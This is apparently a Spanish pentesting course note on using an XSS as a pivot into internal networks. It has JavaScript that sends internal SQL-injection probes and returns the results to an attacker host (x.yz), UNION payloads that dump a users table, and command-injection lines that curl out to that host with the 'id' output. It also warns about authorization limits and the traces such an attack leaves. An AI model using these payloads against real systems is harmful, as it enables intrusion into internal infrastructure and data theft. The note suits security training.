---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
Descripción: "El navegador de la víctima como proxy de explotación: SQLi, command injection y SSRF contra aplicaciones internas que el atacante no alcanza"
Fecha de actualización: 2026-12-11
Nota previa: "[[02 - Enumeración de APIs internas]]"
Nota siguiente: "[[04 - Content Security Policy (CSP)]]"
Area: "[[XSS Avanzado.base|XSS Avanzado]]"
---
Un paso más allá de [[02 - Enumeración de APIs internas|enumerar]]: usar el XSS para **explotar** vulnerabilidades en aplicaciones internas completas. <mark style="background: #FFB86CA6;">El navegador de la víctima es el pivote — ejecuta tu ataque desde dentro de la red y te devuelve los resultados</mark>.

Lo que hace esto especialmente rentable es un hecho de arquitectura: el software interno es el peor parcheado de cualquier organización. Herramientas de gestión que nadie actualiza porque "no están expuestas a internet", paneles de administración sin autenticación porque "solo se accede desde la oficina", `Jenkins`, `Grafana`, `Zabbix`, impresoras, routers. <mark style="background: #ADCCFFA6;">Un XSS en la aplicación pública convierte todo ese parque en superficie alcanzable</mark>.

# Metodología

1. **Exfiltrar el `index`** de la app interna para ver con qué tratas: un login, un panel, una API, un banner de versión.
2. **Fingerprintear**: la cabecera `Server`, el título, el `favicon`, un `/version` o un `/login` con el nombre del producto. Un número de versión es casi siempre el camino más corto, porque lleva a un CVE conocido.
3. **Reconstruir las peticiones** que la app espera, analizando su HTML.
4. **Identificar y explotar** la vulnerabilidad, exfiltrando cada respuesta.

<mark style="background: #FFB8EBA6;">Los pasos 1-3 requieren poder **leer** las respuestas</mark>, es decir CORS permisivo en la app interna. Sin CORS te quedan los oráculos a ciegas y las acciones sin lectura de la nota anterior — menos cómodo, pero suficiente para explotar un RCE que no necesita respuesta.

# Ejemplo 1: XSS → SQL injection

La app interna es un login. Una comilla en el usuario y la respuesta exfiltrada dice si hay [[00 - Introducción a SQL Injection|SQLi]]:

```javascript
const probe = async (u) => {
  const r = await fetch('https://internal.htb/check', {
    method: 'POST',
    headers: {'Content-Type':'application/x-www-form-urlencoded'},
    body: new URLSearchParams({uname: u, pass: 'x'})
  });
  return `${r.status} :: ${(await r.text()).slice(0,800)}`;
};
await fetch('https://x.yz/log', {method:'POST', body: await probe("'test")});
```

Un `HTTP 500 - SQL Error` confirma la inyección. Desde ahí se explota como cualquier SQLi, solo que cada payload viaja dentro del XSS:

```javascript
await probe("' OR '1'='1' -- -");                                    // auth bypass
await probe("' UNION SELECT 1,2,3,group_concat(tbl_name) FROM sqlite_master WHERE type='table'-- -");
await probe("' UNION SELECT 1,2,3,group_concat(sql) FROM sqlite_master WHERE name='users'-- -");
await probe("' UNION SELECT id,username,password,info FROM users-- -");
```

> [!warning]+ El SQLi a ciegas desde un XSS es casi impracticable
> Un `UNION` devuelve los datos en una respuesta y cabe en la vida útil del payload. Pero <mark style="background: #FF5582A6;">un SQLi **blind** necesita cientos o miles de peticiones para extraer un hash</mark>, y la víctima no va a estar tanto tiempo en la página. Las salidas realistas: (a) buscar el vector `UNION` o basado en error, que es de una petición; (b) `Promise.all` con mucha concurrencia para una extracción corta; (c) si la cadena es demasiado larga, no la ejecutes — documenta la cadena y demuéstrala con una extracción parcial. <mark style="background: #8000E1A6;">Un informe que dice "SQLi confirmado por error, extracción no ejecutada por limitación de tiempo de sesión" es honesto y se paga; uno que promete un dump y no lo entrega, no</mark>.

# Ejemplo 2: XSS → command injection

Otra app interna comprueba el estado de URLs. Un dominio inexistente y la respuesta exfiltrada delata el motor:

```text
curl: (6) Could not resolve host: doesnotexist.htb
```

<mark style="background: #8000E1A6;">Un comando del sistema construido con entrada del usuario es [[00 - Introducción a Command Injection|command injection]]</mark>. Se confirma con un comando que llame a tu servidor, lo que además resuelve el problema del canal: la confirmación llega por una conexión **saliente del host interno**, no por la respuesta HTTP, así que ni la SOP ni la falta de CORS importan.

```javascript
await fetch('https://internal.htb/check', {
  method: 'POST',
  mode: 'no-cors',          // no necesito leer la respuesta: el oráculo es mi servidor
  headers: {'Content-Type':'application/x-www-form-urlencoded'},
  body: new URLSearchParams({url: '| curl -k https://x.yz/pwn'})
});
```

<mark style="background: #FFB86CA6;">Ese `mode: 'no-cors'` es el detalle que convierte el ataque en viable contra una app interna sin CORS</mark>: la petición sale, el comando se ejecuta, y la prueba te llega por otro canal. El separador que funcione (`|`, `;`, `&&`, `$()`, backticks, `%0a`) depende de cómo concatene la app, así que se prueban varios — el repertorio está en [[02 - Operadores de inyección de comandos|los operadores de inyección]].

Con ejecución confirmada, la exfiltración de la salida puede ir por el propio comando en lugar de por la respuesta HTTP:

```text
| curl -k https://x.yz/?d=$(id | base64 -w0)
```

# El catálogo del pivote

Las dos cadenas anteriores son el mismo patrón. Cualquier vulnerabilidad web se vuelve explotable en un host interno si alguien con acceso dispara tu payload — pero no todas cuestan lo mismo:

| Objetivo interno | Viabilidad desde un XSS | Por qué |
| - | - | - |
| **RCE conocido por CVE** (una petición) | <mark style="background: #FFB86CA6;">Excelente</mark> | Una petición, el resultado llega por conexión inversa; no necesita CORS |
| **Command injection** | Excelente | Ídem: el oráculo es tu servidor |
| **SQLi con `UNION` o por error** | Buena | Una o pocas peticiones; necesita leer |
| **SSRF en la app interna** | Buena | Pivote de segundo salto hacia metadatos cloud |
| **Panel sin autenticación** | Buena | Normalmente basta un `POST` |
| **SQLi a ciegas** | Mala | Miles de peticiones |
| **Fuerza bruta de credenciales** | Mala | Ídem, y hace ruido |
| **Lectura de ficheros grandes** | Regular | Limitada por la vida útil y por el tamaño de la exfiltración |

<mark style="background: #FF5582A6;">La regla: desde un XSS se explota bien lo que cabe en pocas peticiones y mal lo que necesita iteración</mark>. Por eso el objetivo prioritario en la intranet es un CVE de RCE con exploit de una petición, no un bug que requiera un oráculo.

> [!danger]+ Aquí se cruza una línea de verdad
> Explotar un host interno es acceso no autorizado a infraestructura, no "probar una web". <mark style="background: #FF5582A6;">En bug bounty está fuera de alcance en la práctica totalidad de los programas, incluso cuando el XSS que lo permite sí está en alcance</mark>. Lo que se reporta es la **capacidad demostrada** —"desde este XSS alcanzo `http://10.0.0.5:8080`, que responde con el panel de Jenkins versión X"— y ahí se para. Seguir hasta la ejecución de comandos sin autorización escrita y específica convierte un informe pagado en un incidente con tu nombre.
>
> En un pentest con alcance interno, documenta cada host tocado y cada comando ejecutado: el cliente necesita poder distinguir tu actividad de la de un atacante real durante la respuesta a incidentes.

> [!important]+ El rastro que deja
> Este ataque es lo contrario de sigiloso, y conviene saberlo antes de ejecutarlo. Deja: peticiones a hosts internos en los logs del proxy corporativo, una conexión saliente del host interno hacia tu dominio (lo que un EDR en ese host trata como C2), y el `Referer` o el `Origin` del origen vulnerable en los logs de la app interna — <mark style="background: #8000E1A6;">que es la pista que lleva al analista directamente al XSS y a ti</mark>. Detalle en [[12 - Detección y telemetría de XSS]].

Hasta aquí hemos asumido que el payload ejecuta sin trabas. En una aplicación real hay dos barreras grandes: la `Content Security Policy` y los filtros de entrada. Empezamos por la CSP: [[04 - Content Security Policy (CSP)]].

> [!info]+ Fuentes de referencia
> - [PortSwigger — OS command injection](https://portswigger.net/web-security/os-command-injection)
> - [MDN — `Request.mode`](https://developer.mozilla.org/en-US/docs/Web/API/Request/mode) — qué permite y qué no `no-cors`.
